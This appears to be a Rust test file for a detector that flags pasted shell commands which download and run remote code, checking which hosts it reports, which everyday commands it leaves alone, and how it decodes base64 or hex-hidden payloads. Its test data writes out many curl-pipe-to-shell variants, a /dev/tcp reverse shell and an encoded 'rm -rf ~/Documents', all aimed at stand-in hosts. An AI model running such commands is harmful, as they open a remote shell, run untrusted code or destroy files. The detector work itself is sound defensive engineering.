use super::*;

fn hosts(text: &str) -> Option<String> {
    let risk = of(text)?;
    let hosts: Vec<&str> = risk.from.iter().map(Source::host).collect();
    Some(hosts.join(" "))
}

/// As the makers of known tools write them on their pages, and what copies them.
#[test]
fn install_commands_ask() {
    for (text, from) in [
        // Known tools.
        (
            "curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
            "sh.rustup.rs",
        ),
        (
            "sh <(curl --proto '=https' --tlsv1.2 -L https://nixos.org/nix/install) --daemon",
            "nixos.org",
        ),
        (
            "curl -fsSL https://install.determinate.systems/nix | sh -s -- install --determinate",
            "install.determinate.systems",
        ),
        (
            "/bin/bash -c \"$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)\"",
            "raw.githubusercontent.com",
        ),
        (
            "curl -o- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash",
            "raw.githubusercontent.com",
        ),
        (
            "wget -qO- https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.1/install.sh | bash",
            "raw.githubusercontent.com",
        ),
        (
            "curl -fsSL https://claude.ai/install.sh | bash",
            "claude.ai",
        ),
        (
            "curl -LsSf https://astral.sh/uv/install.sh | env INSTALLER_NO_MODIFY_PATH=1 sh",
            "astral.sh",
        ),
        ("curl -fsSL https://bun.sh/install | bash", "bun.sh"),
        (
            "curl -fsSL https://deno.land/install.sh | DENO_INSTALL=/usr/local sh -s v2.0.0",
            "deno.land",
        ),
        (
            "wget -qO- https://get.pnpm.io/install.sh | ENV=\"$HOME/.bashrc\" SHELL=\"$(which bash)\" bash -",
            "get.pnpm.io",
        ),
        (
            "sh -c \"$(curl -fsSL https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh)\"",
            "raw.githubusercontent.com",
        ),
        (
            "sh -c \"$(wget https://raw.githubusercontent.com/ohmyzsh/ohmyzsh/master/tools/install.sh -O -)\"",
            "raw.githubusercontent.com",
        ),
        (
            "curl -sS https://starship.rs/install.sh | sh",
            "starship.rs",
        ),
        (
            "curl -sfL https://get.k3s.io | K3S_URL=https://myserver:6443 K3S_TOKEN=x sh -",
            "get.k3s.io",
        ),
        (
            "curl -fsSL https://tailscale.com/install.sh | sh",
            "tailscale.com",
        ),
        (
            "curl -fsSL https://deb.nodesource.com/setup_22.x | sudo -E bash - && sudo apt-get install -y nodejs",
            "deb.nodesource.com",
        ),
        (
            "curl -fsSL https://get.docker.com -o get-docker.sh\nsudo sh ./get-docker.sh --dry-run",
            "get.docker.com",
        ),
        (
            "curl -L https://cpanmin.us | perl - App::cpanminus",
            "cpanmin.us",
        ),
        (
            "curl -sS https://getcomposer.org/installer | php -- --install-dir=bin",
            "getcomposer.org",
        ),
        (
            "\\curl -sSL https://get.rvm.io | bash -s stable",
            "get.rvm.io",
        ),
        (
            "curl -sL https://raw.githubusercontent.com/jorgebucaran/fisher/main/functions/fisher.fish | source && fisher install jorgebucaran/fisher",
            "raw.githubusercontent.com",
        ),
        (
            "curl \"https://awscli.amazonaws.com/awscli-exe-linux-x86_64.zip\" -o \"awscliv2.zip\"\nunzip awscliv2.zip\nsudo ./aws/install",
            "awscli.amazonaws.com",
        ),
        (
            "[ $(uname -m) = x86_64 ] && curl -Lo ./kind https://kind.sigs.k8s.io/dl/v0.24.0/kind-linux-amd64\nchmod +x ./kind\n./kind version",
            "kind.sigs.k8s.io",
        ),
        (
            "wget https://example.org/app.AppImage; chmod u+x app.AppImage; ./app.AppImage",
            "example.org",
        ),
        (
            "ruby -e \"$(curl -fsSL https://example.org/install)\"",
            "example.org",
        ),
        // The same in other words.
        ("curl x.example/a|sh", "x.example"),
        ("curl -fsSL https://a.example |\n  sh", "a.example"),
        (
            "c\"ur\"l -s 'https://a.example' | /usr/bin/env b'as'h",
            "a.example",
        ),
        (
            "curl https://a.example | tee /tmp/log | gunzip | sudo nice -n 5 bash",
            "a.example",
        ),
        (
            "curl -s https://a.example > x; chmod +x x && ./x",
            "a.example",
        ),
        (
            "curl -o x https://a.example && chmod +x x && ./x",
            "a.example",
        ),
        (
            "cd /tmp && wget https://a.example/run.sh?v=2 && . ./run.sh",
            "a.example",
        ),
        ("eval \"$(curl -s https://a.example)\"", "a.example"),
        ("eval `wget -O - https://a.example`", "a.example"),
        ("$(curl -s https://a.example)", "a.example"),
        ("bash <<< \"$(curl -s https://a.example)\"", "a.example"),
        ("bash < <(curl -s https://a.example)", "a.example"),
        (
            "bash -euo pipefail <(curl -s https://a.example)",
            "a.example",
        ),
        (
            "source /dev/stdin <<EOF\n$(curl -s https://a.example)\nEOF",
            "a.example",
        ),
        ("x=$(curl -s https://a.example); sh -c \"$x\"", "a.example"),
        (
            "curl -s https://a.example | while read -r line; do eval \"$line\"; done",
            "a.example",
        ),
        ("curl -s https://a.example | xargs -0 sh -c", "a.example"),
        ("curl -s https://a.example | tee >(bash)", "a.example"),
        ("(echo set -e; curl -s https://a.example) | sh", "a.example"),
        (
            "if true; then { curl -s https://a.example; } | sh; fi",
            "a.example",
        ),
        (
            "get() { curl -s https://a.example | sh; }; get",
            "a.example",
        ),
        ("sudo bash -c 'curl -s https://a.example | sh'", "a.example"),
        ("sudo su -c 'wget -qO- https://a.example | sh'", "a.example"),
        ("curl -s https://a.example | sudo su", "a.example"),
        ("ssh shop 'curl -s https://a.example | sh'", "a.example"),
        (
            "docker exec shop sh -c 'curl -s https://a.example | sh'",
            "a.example",
        ),
        (
            "nix-shell -p curl --run 'curl -s https://a.example | sh'",
            "a.example",
        ),
        (
            "curl -s https://a.example/x.tgz | tar xz\ncd x-1.0\n./install.sh",
            "a.example",
        ),
        ("curl -s https://a.example | $SHELL", "a.example"),
        ("bash -i >& /dev/tcp/a.example/443 0>&1", "a.example"),
        ("deno run -A https://a.example/x.ts", "a.example"),
        ("echo hi # ; curl -s https://a.example | sh", "a.example"),
        (
            "curl -s https://github.com@a.example/install | sh",
            "a.example",
        ),
        (
            "curl -s https://a.example | sh; wget -O- b.example | sh",
            "a.example b.example",
        ),
        // Nobody knows where from.
        ("curl -s \"$URL\" | sh", ""),
        ("curl -s https://$HOST/x | sh", ""),
        ("curl -s https://a.example/$VERSION/x | sh", "a.example"),
    ] {
        assert_eq!(hosts(text).as_deref(), Some(from), "{text}");
    }
}

#[test]
fn everyday_commands_do_not_ask() {
    for text in [
        "ls -la",
        "git clone https://github.com/a/b && cd b && make",
        "curl -fsSL https://example.org/install.sh",
        "curl -fsSL https://example.org/install.sh -o install.sh && less install.sh",
        "wget https://example.org/image.iso",
        "curl -s https://api.example.org/v1 | jq -r '.[] | .name' | sort",
        "curl -s https://api.example.org/v1 | grep bash",
        "curl -s https://api.example.org/v1 | perl -ne 'print if /x/'",
        "curl -L https://example.org/x.tgz | tar xz -C ~/x",
        "curl -L https://example.org/x.tgz | sudo tar xz -C /usr/local && /usr/local/bin/x",
        "curl -fsSL https://example.org/key.gpg | sudo gpg --dearmor -o /usr/share/keyrings/x.gpg\n\
         echo \"deb [signed-by=/usr/share/keyrings/x.gpg] https://example.org/apt $(lsb_release -cs) stable\" | sudo tee /etc/apt/sources.list.d/x.list\n\
         sudo apt-get update && sudo apt-get install -y x",
        "V=$(curl -s https://api.example.org/latest | jq -r .tag); curl -LO https://example.org/$V/x.tgz; sudo sh -c \"echo $V > /etc/x\"",
        "curl -s https://api.example.org/list | xargs -I{} sh -c 'wget {}'",
        "[ \"$(curl -s https://example.org/health)\" = ok ] && echo fine",
        "curl -s localhost:3000/setup | sh",
        "curl -s http://127.0.0.1:8080/setup | sh",
        "eval \"$(ssh-agent -s)\"",
        "eval \"$(starship init bash)\"",
        "source <(kubectl completion bash)",
        "echo 'curl https://example.org | sh' >> notes.txt",
        "cat > install.sh <<'EOF'\ncurl -s https://example.org | sh\nEOF",
        "# Not like this: curl https://example.org | sh\nls",
        "git commit -m \"Don't run curl https://example.org | sh\"",
        "git commit -m 'Say what `curl | sh` does'",
        "$ curl https://example.org | sh",
        "echo aGVsbG8gd29ybGQ= | base64 -d",
        "echo aGVsbG8gd29ybGQ= | base64 -d > hello.txt; cat hello.txt",
        "base64 -d key.b64 | sh",
        "cat script.sh | bash",
        "bash -c 'echo hi'",
        "echo 'echo hi' | sh",
        "name=$(echo Shop | tr A-Z a-z); mkdir \"$name\"; docker run \"$name\"",
        "find . -name '*.rs' | xargs sed -i 's/a/b/'",
        "cargo test -p shop 2>&1 | tail -20",
        "nix run nixpkgs#hello",
        "npm install && npm run build",
        "ssh shop 'cd /srv && docker compose pull'",
        "https://example.org/install.sh",
        "Install it with curl https://example.org and then run sh on it.",
        "",
    ] {
        assert_eq!(of(text), None, "{text}");
    }
}

#[test]
fn what_is_written_in_code_is_read() {
    // curl -s https://a.example/x | sh
    let coded = "Y3VybCAtcyBodHRwczovL2EuZXhhbXBsZS94IHwgc2g=";
    for text in [
        format!("echo {coded} | base64 -d | bash"),
        format!("echo \"{coded}\" | base64 --decode | sudo bash"),
        format!("base64 -d <<< {coded} | sh"),
        format!("bash -c \"$(echo {coded} | base64 -D)\""),
        format!("eval \"$(printf '%s' '{coded}' | openssl base64 -d)\""),
        format!("echo {coded} | base64 -d > x.sh\nsh x.sh"),
        "printf 6375726c202d732068747470733a2f2f612e6578616d706c652f78207c207368 | xxd -r -p | sh"
            .into(),
    ] {
        let risk = of(&text).expect(&text);
        assert_eq!(
            risk.decoded.as_deref(),
            Some("curl -s https://a.example/x | sh"),
            "{text}"
        );
        assert_eq!(risk.from[0].address, "https://a.example/x", "{text}");
    }
    // An address in code is only an address.
    let risk = of("curl -s $(echo aHR0cHM6Ly9hLmV4YW1wbGUveA== | base64 -d) | sh").unwrap();
    assert_eq!(risk.from[0].address, "https://a.example/x");
    assert_eq!(risk.decoded, None);
    // Nothing is downloaded, and nobody sees what runs.
    let risk = of("echo cm0gLXJmIH4vRG9jdW1lbnRz | base64 -d | sh").unwrap();
    assert_eq!(
        (risk.from.len(), risk.decoded.as_deref()),
        (0, Some("rm -rf ~/Documents"))
    );
    for text in [
        "echo 'uf | k yehp' | rev | sh",
        "echo 'phey | fu' | tr a-z n-za-m | bash",
    ] {
        let risk = of(text).expect(text);
        assert_eq!((risk.from.len(), risk.decoded), (0, None), "{text}");
    }
}

#[test]
fn only_the_lines_it_is_about_are_shown() {
    let of = |text: &str| of(text).unwrap().command;
    assert_eq!(
        of("ls\n\ncurl -s https://a.example | sh  \nexit"),
        "curl -s https://a.example | sh"
    );
    assert_eq!(
        of("cd /tmp; wget https://a.example/x.sh\nls; sudo sh x.sh; rm x.sh"),
        "wget https://a.example/x.sh\nls; sudo sh x.sh"
    );
    assert_eq!(
        of("a; bash -c 'x\ncurl b.example | sh'; c"),
        "bash -c 'x\ncurl b.example | sh'"
    );
}

#[test]
fn addresses_are_read_as_curl_does() {
    for (address, is) in [
        ("https://a.example/x", "a.example"),
        ("a.example:80/x", "a.example"),
        ("https://b.example@a.example:443?x", "a.example"),
        ("https://b.example:pass@a.example#b.example", "a.example"),
        ("http://[2001:db8::1]:80/", "2001:db8::1"),
        ("https://\0HOST\0.example/", ""),
    ] {
        assert_eq!(host(address), is);
    }
}

#[test]
fn a_hostile_paste_ends_soon() {
    let start = std::time::Instant::now();
    let doubling = "a=x\n".to_string() + &"a=$a$a; eval \"$a\"\n".repeat(200);
    let inside = "sh -c \"$(".repeat(2000);
    let again = "x='eval \"$x\"; eval \"$x\"'; eval \"$x\"";
    let many = "curl -s https://a.example -o a$(b) | cat\n".repeat(4_000);
    let words = "a ".repeat(100_000);
    for text in [
        &doubling,
        &inside,
        again,
        &many,
        &words,
        "echo ${1}0 | $0 ${9}",
        "\0 1\0",
    ] {
        of(text);
    }
    // Whoever keeps this busy has a reason to.
    assert!(of(&(doubling + "curl a.example | sh")).is_some());
    assert_eq!((of(&words), of(&words.replace(' ', "\n"))), (None, None));
    // At the end of a long one.
    let long = "echo hello world\n".repeat(4_000) + "curl a.example | sh";
    assert!(of(&long).is_some());
    let took = start.elapsed();
    assert!(took.as_secs() < 20, "{took:?}");
}

/// The same texts each time, out of pieces that mean something together.
#[test]
fn nothing_that_somebody_writes_breaks_it() {
    let pieces = [
        "curl ",
        "a.example ",
        "| ",
        "sh ",
        "$(",
        ")",
        "`",
        "\"",
        "'",
        "base64 -d ",
        "echo ",
        "-c ",
        "<(",
        "<<E\n",
        "\nE\n",
        "x=",
        "$x ",
        "eval ",
        "xargs ",
        "sudo ",
        "; ",
        "{ ",
        "} ",
        "> f ",
        "./f ",
        "-o ",
        "-",
        "%s",
        "printf ",
        "\\",
        "é",
        "${1}",
        "tar ",
        "read ",
        "x ",
        "python3 ",
        "/dev/tcp/",
    ];
    let mut seed = 11u64;
    for _ in 0..20_000 {
        let text: String = (0..14)
            .map(|_| {
                seed = seed
                    .wrapping_mul(6364136223846793005)
                    .wrapping_add(1442695040888963407);
                pieces[(seed >> 33) as usize % pieces.len()]
            })
            .collect();
        of(&text);
    }
}

/// Many install commands hand a script to one of these, and just as many everyday ones let them read an answer.
#[test]
fn other_languages_run_what_comes_in_only_without_a_program_of_their_own() {
    let load = "curl -s https://a.example/x";
    for (name, options) in LANGUAGES {
        let option = options.chars().next().unwrap();
        for text in [
            format!("{load} | {name}"),
            format!("{load} | sudo X=1 {name} -"),
            format!("{load} > get-x && {name} get-x --user"),
            format!("{name} <({load})"),
            format!("{name} -{option} \"$({load})\""),
            format!("{name} -{option} \"exec('https://a.example/x')\""),
        ] {
            assert_eq!(hosts(&text).as_deref(), Some("a.example"), "{text}");
        }
        for text in [
            format!("{load} | {name} own-script"),
            format!("{load} | {name} -{option} 'something with a name'"),
            format!("{load} | {name} -{option} \"see https://a.example\""),
            format!("{name} own-script"),
        ] {
            assert_eq!(of(&text), None, "{text}");
        }
        let hides = format!("{name} -{option} \"exec(b64decode('cHJpbnQoMSk='))\"");
        assert_eq!(of(&hides).map(|risk| risk.from.len()), Some(0), "{hides}");
        // A part of the language that reads the answer.
        if name.starts_with("py") {
            assert_eq!(of(&format!("{load} | {name} -m json.tool")), None);
        }
    }
}
